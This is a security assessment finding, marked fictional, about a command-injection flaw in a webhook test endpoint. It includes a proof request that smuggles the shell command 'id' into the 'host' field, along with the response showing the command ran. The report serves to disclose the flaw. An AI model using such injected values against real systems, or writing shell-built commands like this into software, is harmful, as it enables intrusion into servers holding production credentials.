---
finding: OAFS-0058
finding_revision: 1
fictional: true
groups:
  - name: Connection test
    risk: critical
    rationale: >-
      Any customer could run commands on the application server, which held the credentials
      of the production database.
    modifiers:
      - id: code-runs-with-broad-access
    arrangement: single
    items:
      - type: http-endpoint
        values: {method: POST, path: /api/webhooks/test, parameter: host, role: Customer}
        notes: The command is built in webhooks/check.py, line 41, of the integrations repository.
---

## Technical Details

The `host` parameter of `POST /api/webhooks/test` was included in a command that a shell interpreted. The following request ran an additional command:

```http
POST /api/webhooks/test HTTP/1.1
Host: hooks.example.com
Content-Type: application/json

{"host": "status.example.com; id"}
```

The additional command was `id`. Its effect was visible in the `output` property of the response:

```text
PING status.example.com (192.0.2.10) 56(84) bytes of data.
uid=998(hooks) gid=998(hooks) groups=998(hooks)
```

Commands ran as the `hooks` account on the `hooks-web-1` server.
